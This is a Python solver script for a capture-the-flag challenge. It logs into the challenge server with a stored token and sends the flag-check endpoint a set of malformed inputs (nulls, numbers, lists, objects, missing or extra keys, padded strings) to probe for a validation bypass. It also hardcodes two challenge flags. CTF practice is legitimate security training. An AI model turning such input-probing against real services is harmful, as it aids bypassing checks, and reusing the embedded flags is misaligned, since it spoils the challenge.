#!/usr/bin/env python3
import http.cookiejar
import json
import time
import urllib.error
import urllib.request
from pathlib import Path


BASE = "http://chal4.teagod.tech:6767"
HERE = Path(__file__).resolve().parent
TOKEN_FILE = HERE.parents[4] / ".token"

S2 = "NHNC{53c0nd_f14g_bu7_6767676767676767_41m057_501v3_7h3_ch41_k33p_g01ng_6767676767676767676767}"
S3 = "NHNC{y0u_c4n_3n73r_7h15_f14g_n0w_4nd_g37_7h3_f1n41_f14g_GG3Z0w0w0w0w0w0w0w0w0w0w0w0w0w0}"


class Client:
    def __init__(self):
        jar = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))

    def post(self, path, payload, timeout=20):
        body = json.dumps(payload).encode()
        req = urllib.request.Request(
            BASE + path,
            data=body,
            method="POST",
            headers={"Content-Type": "application/json", "User-Agent": "attempt10-flag-oracle"},
        )
        started = time.time()
        try:
            with self.opener.open(req, timeout=timeout) as r:
                text = r.read().decode("utf-8", errors="replace")
                return r.status, round(time.time() - started, 3), text
        except urllib.error.HTTPError as e:
            text = e.read().decode("utf-8", errors="replace")
            return e.code, round(time.time() - started, 3), text


def compact_body(text):
    try:
        return json.loads(text)
    except Exception:
        return text[:500]


def main():
    token = TOKEN_FILE.read_text().strip()
    c = Client()
    status, dt, body = c.post("/api/auth/login", {"token": token})
    token = None
    print("ORACLE10_LOGIN", status, dt)
    if status != 200:
        print(compact_body(body))
        return 2

    cases = [
        ("all_blank", {"flag1": "", "flag2": "", "flag3": ""}),
        ("known_23_blank1", {"flag1": "", "flag2": S2, "flag3": S3}),
        ("known_23_space1", {"flag1": " ", "flag2": S2, "flag3": S3}),
        ("known_23_prefix1", {"flag1": "NHNC{", "flag2": S2, "flag3": S3}),
        ("known_23_badclose1", {"flag1": "NHNC{}", "flag2": S2, "flag3": S3}),
        ("known_23_lower_prefix1", {"flag1": "nhnc{}", "flag2": S2, "flag3": S3}),
        ("known_23_none1", {"flag1": None, "flag2": S2, "flag3": S3}),
        ("known_23_num1", {"flag1": 0, "flag2": S2, "flag3": S3}),
        ("known_23_list1", {"flag1": [], "flag2": S2, "flag3": S3}),
        ("known_23_obj1", {"flag1": {}, "flag2": S2, "flag3": S3}),
        ("missing1", {"flag2": S2, "flag3": S3}),
        ("extra_key", {"flag1": "", "flag2": S2, "flag3": S3, "debug": True}),
        ("trim_s2", {"flag1": "", "flag2": " " + S2 + " ", "flag3": S3}),
        ("trim_s3", {"flag1": "", "flag2": S2, "flag3": "\n" + S3 + "\t"}),
        ("known_2_only", {"flag1": "", "flag2": S2, "flag3": ""}),
        ("known_3_only", {"flag1": "", "flag2": "", "flag3": S3}),
    ]

    for name, payload in cases:
        status, dt, body = c.post("/api/flags/check", payload)
        parsed = compact_body(body)
        print("CASE", name, "STATUS", status, "TIME", dt)
        print(json.dumps(parsed, ensure_ascii=False, sort_keys=True) if not isinstance(parsed, str) else parsed)


if __name__ == "__main__":
    raise SystemExit(main())
